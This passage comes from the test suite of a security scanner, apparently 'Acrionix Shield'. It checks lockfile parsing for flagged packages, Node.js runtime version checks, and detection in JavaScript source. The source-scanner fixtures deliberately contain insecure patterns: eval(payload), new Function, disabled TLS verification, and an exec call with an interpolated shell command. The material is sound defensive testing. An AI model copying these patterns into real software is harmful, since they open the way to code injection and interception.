  assert(!(await runSupplyChainScan(path.join(FIXTURE_DIR, 'mongoose-patched'))).some(r => r.advisory?.includes('CVE-2026-125120')), 'Does not flag patched Mongoose');
  writeFixture('yarn-berry/yarn.lock', '__metadata:\n  version: 8\n"@keyv/memcache@npm:^6.0.0":\n  version: 6.0.0\n  resolution: "@keyv/memcache@npm:6.0.0"\n');
  assert((await runSupplyChainScan(path.join(FIXTURE_DIR, 'yarn-berry'))).some(r => r.package === '@keyv/memcache' && r.type === 'compromised-package'), 'Parses scoped Yarn Berry packages');
  writeFixture('yarn-alias/yarn.lock', '"alias@npm:mongoose@^8.0.0":\n  version: 8.24.2\n  resolution: "mongoose@npm:8.24.2"\n');
  assert((await runSupplyChainScan(path.join(FIXTURE_DIR, 'yarn-alias'))).some(r => r.package === 'mongoose' && r.advisory?.includes('CVE-2026-125120')), 'Checks Yarn alias against underlying package');
  writeFixture('pnpm-v9/pnpm-lock.yaml', 'lockfileVersion: 9.0\npackages:\n  keyv@6.0.0:\n    resolution: {integrity: sha512-x}\n  \'@keyv/memcache@6.0.0\':\n    resolution: {integrity: sha512-y}\n');
  assert((await runSupplyChainScan(path.join(FIXTURE_DIR, 'pnpm-v9'))).filter(r => r.type === 'compromised-package').length === 2, 'Parses unscoped and scoped pnpm v9 packages');
  writeFixture('pnpm-v6-peers/pnpm-lock.yaml', 'lockfileVersion: \'6.0\'\npackages:\n  /mongoose@8.24.2(supports-color@8.1.1)(aws-sdk@2.0.0):\n    resolution: {integrity: sha512-x}\n');
  assert((await runSupplyChainScan(path.join(FIXTURE_DIR, 'pnpm-v6-peers'))).some(r => r.package === 'mongoose' && r.advisory?.includes('CVE-2026-125120')), 'Checks pnpm v6 package with multiple peer suffixes');

  // Node.js runtime (Node2Shell)
  writeFixture('node-runtime/Dockerfile', 'FROM node:24.22.0-alpine AS build\nFROM node:24.22.1-bookworm-slim\nFROM node:22\nFROM node:20.19.0\nFROM node:lts\nFROM nodered/node-red:4\n');
  writeFixture('node-runtime/.nvmrc', 'v26.12.0\n');
  const node = await runSupplyChainScan(path.join(FIXTURE_DIR, 'node-runtime'), {});
  const nodeAt = (line) => node.filter(r => r.file === 'Dockerfile' && r.line === line);
  assert(nodeAt(1).some(r => r.type === 'node-runtime-vulnerable'), 'node:24.22.0-alpine flagged as unpatched');
  assert(nodeAt(2).length === 0, 'node:24.22.1-bookworm-slim (patched) not flagged');
  assert(nodeAt(3).some(r => r.type === 'node-runtime-unverified' && r.severity === 'medium'), 'Floating node:22 reported as unverified');
  assert(nodeAt(4).some(r => r.type === 'node-runtime-vulnerable' && /end-of-life/.test(r.description)), 'Node 20 reported as end-of-life');
  assert(nodeAt(5).some(r => r.type === 'node-runtime-unverified'), 'node:lts reported as unverified');
  assert(nodeAt(6).length === 0, 'Non-official node images are ignored');
  assert(node.some(r => r.file === '.nvmrc' && r.type === 'node-runtime-vulnerable'), '.nvmrc v26.12.0 flagged as unpatched dev pin');
  assert(!node.some(r => r.type === 'missing-lockfile'), 'Node runtime check alone does not imply an npm project');
}

// ===== MAIN =====

async function testJavaScriptScanner() {
  console.log('\n  \x1b[1m📜 JavaScript Source Tests\x1b[0m\n');
  writeFixture('javascript-test/src/app.js', 'eval(payload);\nnew Function(source);\n');
  writeFixture('javascript-test/src/client.tsx', 'const options = { rejectUnauthorized: false };\n');
  writeFixture('javascript-test/src/process.mjs', 'import { exec } from "node:child_process";\nexec(`git show ${revision}`);\n');
  writeFixture('javascript-test/node_modules/ignored.js', 'eval(payload);\n');
  writeFixture('javascript-test/dist/ignored.js', 'eval(payload);\n');
  writeFixture('javascript-test/src/ignored.js', '// eval(payload);\nconst safe = document.createTextNode(input);\n');
  const findings = await runJavaScriptScan(path.join(FIXTURE_DIR, 'javascript-test'));
  assert(findings.length === 4, 'Finds four source review signals while skipping comments and generated dependencies');
  for (const type of ['js-eval', 'js-function-constructor', 'js-shell-command-template', 'js-insecure-tls']) {
    assert(findings.some(f => f.type === type), `Detects ${type}`);
  }
  assert(findings.every(f => f.line > 0 && !f.match), 'Findings include source locations without echoing source text');
  const ignored = await runJavaScriptScan(path.join(FIXTURE_DIR, 'javascript-test'), { ignorePatterns: ['src/app\\.js'] });
  assert(ignored.length === 2 && ignored.some(f => f.type === 'js-insecure-tls'), 'Configured ignorePatterns apply to JavaScript source');
  const cli = path.join(__dirname, '../src/cli.js');
  const jsonRun = spawnSync(process.execPath, [cli, 'scan-js', '--dir', path.join(FIXTURE_DIR, 'javascript-test'), '--json'], { encoding: 'utf8' });
  assert(jsonRun.status === 0 && JSON.parse(jsonRun.stdout).javascript.length === 4, 'scan-js CLI returns the JavaScript findings in JSON');
  const ciRun = spawnSync(process.execPath, [cli, 'scan-js', '--dir', path.join(FIXTURE_DIR, 'javascript-test'), '--ci'], { encoding: 'utf8' });
  assert(ciRun.status === 1, 'scan-js --ci fails when review findings exist');
  const typoRun = spawnSync(process.execPath, [cli, 'scan-jss'], { encoding: 'utf8' });
  assert(typoRun.status === 2, 'Unknown scanner command fails instead of reporting a clean scan');
}

async function main() {
  console.log('\n  ╔══════════════════════════════════════╗');
  console.log('  ║     ACRIONIX SHIELD — TEST SUITE     ║');
  console.log('  ╚══════════════════════════════════════╝');

  setup();

  try {
    await testLeakScanner();
    await testJavaScriptScanner();
    await testSupplyChainScanner();
    await testPythonScanner();
    await testDockerScanner();
    await testJavaScanner();
    await testRubyScanner();
    await testGoScanner();
    await testPhpScanner();
    await testDotnetScanner();
    await testGitScanner();
    await testActionsScanner();
    await testAdvisoryRanges();
    await testCrossScannerRegressions();
  } finally {
    cleanup();
  }

  console.log(`\n  ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━`);
  console.log(`  Results: ${passed} passed, ${failed} failed`);
  console.log(`  ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n`);

  process.exit(failed > 0 ? 1 : 0);
}

main();
